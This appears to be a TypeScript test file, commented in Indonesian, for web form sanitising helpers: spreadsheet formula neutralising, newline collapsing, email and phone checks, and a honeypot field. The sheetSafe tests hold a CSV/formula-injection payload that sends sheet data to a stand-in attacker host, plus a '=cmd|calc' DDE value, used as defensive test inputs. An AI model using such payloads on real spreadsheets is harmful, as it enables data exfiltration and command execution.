import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import {
  DEFAULT_MAX_LENGTH,
  isEmail,
  kenaJebakan,
  nomorTeleponWajar,
  oneLine,
  readField,
  sheetSafe,
  sheetSafePayload,
} from '../app/lib/formInput.ts';

describe('readField', () => {
  it('memangkas spasi di ujung', () => {
    assert.equal(readField('  Budi Santoso  '), 'Budi Santoso');
  });

  it('membatasi panjang isian', () => {
    const panjang = 'a'.repeat(5000);
    assert.equal(readField(panjang).length, DEFAULT_MAX_LENGTH);
    assert.equal(readField(panjang, 10).length, 10);
  });

  it('mengembalikan string kosong untuk apa pun yang bukan teks', () => {
    for (const nilai of [undefined, null, 42, {}, [], true]) {
      assert.equal(readField(nilai), '');
    }
  });
});

describe('sheetSafe', () => {
  it('menetralkan setiap karakter pembuka rumus', () => {
    for (const awalan of ['=', '+', '-', '@']) {
      const jahat = `${awalan}IMPORTXML("https://penyerang/?d="&JOIN(",",A1:Z200))`;
      assert.equal(sheetSafe(jahat), `'${jahat}`);
    }
  });

  it('membiarkan nilai biasa apa adanya', () => {
    for (const nilai of ['Budi Santoso', 'toko@contoh.com', '628123456789', 'Rp10-50 juta']) {
      assert.equal(sheetSafe(nilai), nilai);
    }
  });

  it('menjaga nomor telepon yang sah tetap utuh, cuma tidak dieksekusi', () => {
    // Kalau karakternya dibuang alih-alih dikutip, nomor ini rusak jadi "62812...".
    assert.equal(sheetSafe('+628123456789'), "'+628123456789");
  });

  it('tidak tersandung string kosong', () => {
    assert.equal(sheetSafe(''), '');
  });
});

describe('sheetSafePayload', () => {
  it('membersihkan seluruh nilai teks dan membiarkan tipe lain', () => {
    const hasil = sheetSafePayload({
      nama: '=cmd|calc',
      jumlah: 3,
      catatan: 'biasa saja',
      kosong: null,
    });
    assert.deepEqual(hasil, {
      nama: "'=cmd|calc",
      jumlah: 3,
      catatan: 'biasa saja',
      kosong: null,
    });
  });
});

describe('oneLine', () => {
  it('meruntuhkan blok palsu jadi satu baris', () => {
    const palsu = 'Budi\n\n*Lead Baru dari Website SDBI*\nNama: Penipu\nWhatsApp: 628999';
    const hasil = oneLine(palsu);
    assert.doesNotMatch(hasil, /\n/);
    assert.equal(hasil, 'Budi *Lead Baru dari Website SDBI* Nama: Penipu WhatsApp: 628999');
  });

  it('ikut menangani carriage return dan tab', () => {
    assert.equal(oneLine('a\r\nb\tc'), 'a b c');
  });

  it('membiarkan teks satu baris apa adanya', () => {
    assert.equal(oneLine('Toko Maju Jaya'), 'Toko Maju Jaya');
  });
});

/**
 * Satu pola untuk seluruh formulir. Sebelumnya ditulis ulang di empat tempat
 * dengan dua varian, dua di antaranya sisi klien dan sisi server dari formulir
 * yang sama, sehingga tombol beli bisa menolak alamat yang diterima server.
 */
describe('isEmail', () => {
  it('menerima bentuk alamat yang wajar', () => {
    for (const value of [
      'orang@contoh.com',
      'nama.belakang+tag@sub.contoh.co.id',
      'a@b.id',
    ]) {
      assert.equal(isEmail(value), true, `seharusnya diterima: "${value}"`);
    }
  });

  it('menolak yang jelas bukan alamat', () => {
    for (const value of ['', 'orang', 'orang@', '@contoh.com', 'orang contoh@x.com', 'orang@contoh']) {
      assert.equal(isEmail(value), false, `seharusnya ditolak: "${value}"`);
    }
  });

  /**
   * Ekor domain minimal dua huruf, bagian paling ketat dari keempat pola lama.
   * Tidak ada TLD satu huruf, jadi tidak ada alamat sah yang hilang.
   */
  it('menolak ekor domain satu huruf', () => {
    assert.equal(isEmail('orang@contoh.c'), false);
  });
});

describe('kenaJebakan', () => {
  it('menangkap kiriman yang mengisi isian tersembunyi', () => {
    assert.equal(kenaJebakan({ nama: 'Bot', situs: 'https://spam.example' }), true);
  });

  // Manusia tidak pernah melihat isiannya, jadi yang datang dari mereka selalu
  // kosong atau tidak ada sama sekali (klien lama yang belum memuat isiannya).
  it('meloloskan kiriman manusia', () => {
    assert.equal(kenaJebakan({ nama: 'Budi', situs: '' }), false);
    assert.equal(kenaJebakan({ nama: 'Budi', situs: '   ' }), false);
    assert.equal(kenaJebakan({ nama: 'Budi' }), false);
    assert.equal(kenaJebakan({ nama: 'Budi', situs: 42 }), false);
  });
});

describe('nomorTeleponWajar', () => {
  it('menerima nomor Indonesia dan internasional yang lazim', () => {
    for (const nomor of ['+6281234567890', '+6591234567', '+14155552671']) {
      assert.equal(nomorTeleponWajar(nomor), true, nomor);
    }
  });

  it('menolak nomor yang terlalu pendek atau terlalu panjang', () => {
    for (const nomor of ['', '-', '+62123', '+6281234567890123']) {
      assert.equal(nomorTeleponWajar(nomor), false, nomor);
    }
  });
});
